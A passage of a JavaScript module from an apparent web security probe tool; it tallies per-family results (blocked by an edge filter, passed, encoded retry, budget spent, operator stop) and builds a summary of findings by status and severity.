          ctx.log(`blocked ${script.id} · ${target.url}`);
        } else if (encodedRun) {
          /* The encoded rung reached the app, but only as an encoded string:
             that is not the payload arriving, so it cannot count as a pass. */
          row._encoded += 1;
        } else {
          row._passed += 1;
        }
      } catch (err) {
        if (err.code === 'FAMILY_BUDGET') {
          row._budgetHit = true;
          row.note = `family budget (${row._quota} requests) spent`;
          ctx.script = null;
          ctx.transform = null;
          break;
        }
        if (err.code === 'BUDGET' || err.code === 'STOPPED') {
          row.note = err.code === 'BUDGET' ? 'request budget exhausted' : 'stopped by operator';
          budgetHit = err.code === 'BUDGET';
          ctx.script = null;
          ctx.transform = null;
          break;
        }
        row.status = 'error';
        row.note = err.message;
        ctx.log(`probe ${script.id} failed · ${err.message}`);
      } finally {
        ctx.script = null;
        ctx.transform = null;
      }
    }
    if (budgetHit) break;
  }

  /* Final status per family, with the evidence that produced it. */
  for (const row of ctx.scripts) {
    if (row.status === 'error') { /* keep the error */ }
    else if (row._proven) row.status = 'proven';
    else if (row._attempted === 0) {
      row.status = budgetHit ? 'skipped' : 'not-applicable';
      row.note = budgetHit ? `not reached: ${ctx.budget.max} request budget spent` : 'no endpoint with the shape this family needs';
    } else if (row._blocked > 0 && row._passed === 0) {
      row.status = 'blocked';
      row.note = `edge filter answered on ${row._blocked}/${row._attempted} target(s); payload did not reach the app` +
        (row._encoded ? ` (encoded retry passed the filter but proved nothing)` : '');
    } else if (row._blocked > 0) {
      row.status = 'inconclusive';
      row.note = `${row._passed}/${row._attempted} target(s) passed the filter without a verified hit; ${row._blocked} blocked`;
    } else if (row._encoded > 0) {
      row.status = 'blocked';
      row.note = 'plain payloads blocked; encoded retry passed the filter but reached the app encoded, so nothing was proven';
    } else if (row._passed > 0) {
      row.status = 'no-signal';
      row.note = row.bypass ? `filter passed via ${row.bypass}, verifier did not fire` : `${row._passed} target(s) tested, verifier did not fire`;
    } else if (row._attempted > 0) {
      row.status = 'inconclusive';
      row.note = 'attempted, no verdict inside the family budget';
    }
    if (row._budgetHit) row.note = `${row.note ? `${row.note} · ` : ''}family budget spent`;
    delete row._attempted;
    delete row._blocked;
    delete row._passed;
    delete row._encoded;
    delete row._proven;
    delete row._budgetHit;
    delete row._quota;
  }

  if (ctx.dispatcher) {
    try { await ctx.dispatcher.close(); } catch (_) { /* already closed */ }
  }
  return summarize(ctx, families, targets);
}

function summarize(ctx, families, targets) {
  const byStatus = ctx.scripts.reduce((acc, row) => {
    acc[row.status] = (acc[row.status] || 0) + 1;
    return acc;
  }, {});
  return {
    ok: true,
    targets: targets.length,
    families,
    requests: ctx.requests,
    budget: ctx.budget.max,
    findings: ctx.findings,
    scripts: ctx.scripts,
    counts: {
      ...ctx.findings.reduce((acc, f) => {
        acc[f.severity] = (acc[f.severity] || 0) + 1;
        return acc;
      }, {}),
      byStatus,
    },
  };
}

module.exports = { runProbe, FAMILIES, META, normalizeFamilies, normalizeTargets, pointsFor, SCRIPTS: familyScripts };